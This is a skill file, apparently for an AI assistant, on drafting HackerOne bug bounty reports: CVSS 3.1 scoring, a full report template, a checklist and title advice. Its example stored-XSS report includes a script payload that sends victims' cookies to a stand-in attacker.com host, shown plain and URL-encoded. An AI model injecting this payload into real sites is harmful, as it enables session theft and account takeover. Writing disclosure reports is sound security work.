---
name: bug-bounty-report
description: >
  Bug bounty vulnerability report writing skill for HackerOne submissions. Use this skill whenever a user
  wants to write, draft, improve, or format a vulnerability report for a bug bounty program. Trigger on
  keywords like "write a report", "draft a report", "report this vuln", "submit to HackerOne", "H1 report",
  "bug report", "vulnerability report", "write up", "writeup", "CVSS score", "severity", "proof of concept",
  "PoC", "reproduction steps", or any request to document a security finding for submission. Also trigger
  when the user describes a vulnerability and asks what to do with it next.
---

# Bug Bounty Report Writing Skill (HackerOne)

## Overview

This skill guides Claude through writing a complete, high-quality vulnerability report for HackerOne submission. A well-written report maximizes the chance of triage acceptance, accurate severity assessment, and a fair bounty. Claude should draft the full report, calculate CVSS score, and suggest improvements before the user submits.

---

## Step 1: Information Gathering

Before writing, collect the following from the user. Ask for anything missing in a single message — do not ask one question at a time.

**Required:**
- Vulnerability type (e.g. XSS, IDOR, SSRF, RCE, SQLi, auth bypass, etc.)
- Affected URL / endpoint / parameter
- Steps to reproduce (even rough notes — Claude will clean them up)
- What the impact is (what can an attacker do?)
- Any evidence: screenshots, HTTP request/response, PoC code

**Optional but improves report quality:**
- Affected user roles (unauthenticated, regular user, admin)
- Whether the issue is persistent or reflected/one-time
- Any remediation ideas
- Program name (helps tailor tone)

---

## Step 2: CVSS 3.1 Scoring

Calculate a CVSS 3.1 Base Score based on the vulnerability details. Always show your working.

### CVSS 3.1 Base Metrics

**Attack Vector (AV):**
| Value | When to use |
|-------|-------------|
| Network (N) | Exploitable remotely over the internet — most web vulns |
| Adjacent (A) | Requires same network segment |
| Local (L) | Requires local access |
| Physical (P) | Requires physical device access |

**Attack Complexity (AC):**
| Value | When to use |
|-------|-------------|
| Low (L) | No special conditions required — reproducible reliably |
| High (H) | Requires specific conditions (race condition, MitM position, etc.) |

**Privileges Required (PR):**
| Value | When to use |
|-------|-------------|
| None (N) | No auth required |
| Low (L) | Regular authenticated user |
| High (H) | Admin/privileged account required |

**User Interaction (UI):**
| Value | When to use |
|-------|-------------|
| None (N) | No victim interaction needed |
| Required (R) | Victim must click a link, visit a page, etc. |

**Scope (S):**
| Value | When to use |
|-------|-------------|
| Unchanged (U) | Impact limited to the vulnerable component |
| Changed (C) | Impact extends beyond the vulnerable component (e.g. stored XSS affecting other users, SSRF reaching internal services) |

**Confidentiality / Integrity / Availability (CIA):**
| Value | When to use |
|-------|-------------|
| None (N) | No impact |
| Low (L) | Partial/limited impact |
| High (H) | Full/complete impact |

### Severity Ranges
| Score | Severity |
|-------|----------|
| 0.0 | None |
| 0.1–3.9 | Low |
| 4.0–6.9 | Medium |
| 7.0–8.9 | High |
| 9.0–10.0 | Critical |

### Common Vulnerability Baselines

Use these as starting points, then adjust:

| Vuln Type | Typical CVSS | Notes |
|-----------|-------------|-------|
| Stored XSS (no auth) | 8.2–9.0 | Scope:Changed if affects other users |
| Reflected XSS | 6.1 | UI:Required usually |
| IDOR (read sensitive data) | 6.5–7.5 | Depends on data sensitivity |
| IDOR (write/delete) | 8.1 | Higher if no auth required |
| SQLi (read) | 7.5 | Network, Low AC, No PR |
| SQLi (write/RCE) | 9.8 | Critical |
| SSRF (internal network) | 8.6 | Scope:Changed |
| SSRF (blind) | 5.0–6.0 | Lower impact if no data exfil |
| Auth bypass | 8.1–9.8 | Depends on what's bypassed |
| RCE | 9.8–10.0 | Almost always Critical |
| Open redirect | 4.7 | Usually Medium |
| Subdomain takeover | 8.1 | High — full control of subdomain |

### CVSS String Format
Always include the full vector string in the report:
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
```

---

## Step 3: Draft the Report

Use this exact structure for HackerOne reports. Write in clear, professional English. Be specific — vague reports get closed.

---

### Report Template

```markdown
## Summary

[2–4 sentences. State: what the vulnerability is, where it exists, and what an attacker can do with it.
Lead with impact. Do not bury the lede.]

Example:
"A stored Cross-Site Scripting (XSS) vulnerability exists in the profile bio field at
https://example.com/settings/profile. An attacker can inject arbitrary JavaScript that
executes in the context of any user who views the attacker's profile, enabling session
hijacking, credential theft, or account takeover."

---

## Severity

**CVSS 3.1 Score:** X.X (Severity Label)
**Vector:** CVSS:3.1/AV:_/AC:_/PR:_/UI:_/S:_/C:_/I:_/A:_

**Justification:**
- AV:Network — exploitable over the internet with no physical/local access required
- AC:Low — no special conditions or race conditions required
- PR:Low — requires a regular authenticated account
- UI:None — victim does not need to take any action
- S:Changed — injected script executes in other users' browser contexts
- C:High — attacker can exfiltrate session tokens and sensitive data
- I:High — attacker can perform actions on behalf of the victim
- A:None — no availability impact

---

## Vulnerability Details

**Type:** [CWE-XX — Vulnerability Name]
**Affected Component:** [URL, endpoint, parameter, or feature]
**Authentication Required:** [None / Regular User / Admin]
**Affected Users:** [Just the attacker / All users / Specific role]

[1–2 paragraphs explaining the root cause. Why does this vulnerability exist?
What is the application doing wrong? E.g. "The application renders user-supplied
input from the `bio` parameter directly into the DOM without sanitization or encoding."]

---

## Steps to Reproduce

[Be precise. Include every click, every field value, every HTTP request. Assume the
triager has never used this application before. Number every step.]

1. Log in to https://example.com with a regular user account.
2. Navigate to **Settings → Profile** at `https://example.com/settings/profile`.
3. In the **Bio** field, enter the following payload:
   ```
   <script>document.location='https://attacker.com/steal?c='+document.cookie</script>
   ```
4. Click **Save Profile**.
5. Log out and log in as a second (victim) user.
6. Navigate to the attacker's profile at `https://example.com/user/<attacker_id>`.
7. Observe that the injected script executes and the victim's cookies are sent to `attacker.com`.

---

## Proof of Concept

[Include at minimum: the raw HTTP request, a screenshot of the vulnerability triggering,
and any PoC code. If you have a video, mention it. For blind vulns, show OOB callback evidence.]

**HTTP Request:**
```http
POST /settings/profile HTTP/1.1
Host: example.com
Cookie: session=<your_session>
Content-Type: application/x-www-form-urlencoded

bio=%3Cscript%3Edocument.location%3D%27https%3A%2F%2Fattacker.com%2Fsteal%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E
```

**HTTP Response:**
```http
HTTP/1.1 200 OK
...
[Show the response confirming the payload was saved/reflected]
```

[Attach screenshots here — label them clearly:
- screenshot_1_payload_injected.png
- screenshot_2_xss_triggered.png
- screenshot_3_cookies_exfiltrated.png]

---

## Impact

[This is the most important section for bounty amount. Be specific and realistic.
What can an attacker actually do? Who is affected? What data is at risk?
Connect the vulnerability to real-world consequences.]

An unauthenticated attacker can exploit this vulnerability to:

1. **Account Takeover** — Steal session cookies and hijack any user account that views the attacker's profile, including administrator accounts.
2. **Credential Theft** — Inject a fake login form to phish credentials from victims.
3. **Data Exfiltration** — Access any data visible to the victim user including PII, payment information, or private messages.
4. **Worm Potential** — The XSS could be weaponized to self-propagate if profile views trigger automatic follows or notifications.

This vulnerability requires no victim interaction beyond viewing a profile, which is a standard user behavior on the platform, making exploitation highly feasible at scale.

---

## Remediation

[Provide specific, actionable fix guidance. This shows professionalism and helps the team.]

1. **Encode output** — HTML-encode all user-supplied content before rendering it in the DOM. Use a library such as DOMPurify for client-side rendering or your framework's built-in escaping for server-side rendering.
2. **Content Security Policy** — Implement a strict CSP header to prevent inline script execution: `Content-Security-Policy: default-src 'self'; script-src 'self'`
3. **Input validation** — Reject or sanitize inputs containing HTML tags at the API layer as a defense-in-depth measure.

---

## References

- [CWE-79: Improper Neutralization of Input During Web Page Generation (XSS)](https://cwe.mitre.org/data/definitions/79.html)
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
```

---

## Step 4: Quality Check

Before handing the report to the user, review against this checklist:

**Completeness:**
- [ ] Summary states impact in the first sentence
- [ ] CVSS score with full vector string and per-metric justification
- [ ] Steps to reproduce are numbered and complete — a stranger could follow them
- [ ] At least one HTTP request/response pair included
- [ ] Screenshots or PoC code attached or noted
- [ ] Impact section explains real-world consequences, not just technical description
- [ ] Remediation is specific, not generic ("sanitize inputs" alone is not enough)

**Quality:**
- [ ] No spelling or grammar errors
- [ ] No vague language ("it might be possible to..." → be definitive or say "under the following conditions...")
- [ ] CWE reference included
- [ ] Report is self-contained — triager should not need to ask follow-up questions

**HackerOne Specific:**
- [ ] Title follows format: `[Vuln Type] in [Feature/Endpoint] allows [Impact]`
  - Good: `Stored XSS in profile bio allows account takeover of any user`
  - Bad: `XSS found`
- [ ] Severity matches CVSS score (do not over or under claim)
- [ ] Weakness field set to correct CWE
- [ ] Assets field points to correct asset in scope

---

## Step 5: Title Generation

Generate 2–3 title options following the format:
```
[Vuln Type] in [Feature] allows [Impact] [scope qualifier if needed]
```

Examples:
- `Stored XSS in profile bio field allows account takeover of any authenticated user`
- `IDOR in /api/v1/invoices/{id} allows unauthenticated access to all customer invoices`
- `SSRF via webhook URL parameter allows access to internal AWS metadata service`

Pick the most accurate and impactful title. Avoid clickbait or exaggeration — triagers penalize inflated reports.

---

## Tone and Style Notes

- Write in third person or neutral voice ("An attacker can..." not "I can...")
- Be confident and precise, not speculative
- Do not apologize or over-hedge ("this might potentially possibly be an issue")
- Do not threaten or pressure the program ("I will disclose publicly if...")
- Keep the Summary short — triagers read hundreds of reports; respect their time
- The Impact section is where you advocate for severity — be thorough here

---

## Common Mistakes to Avoid

| Mistake | Why it hurts |
|---------|-------------|
| No PoC or reproduction steps | Report gets closed as "needs more info" |
| Overstating severity | Erodes trust, lower bounty after retriage |
| Understating impact | Lower bounty than you deserve |
| CVSS vector doesn't match description | Triager will recalculate and reduce |
| Vague title | Report gets deprioritized in the queue |
| Reporting out-of-scope assets | Immediate close, may affect reputation |
| Duplicate claim without checking | Marked duplicate, no bounty |
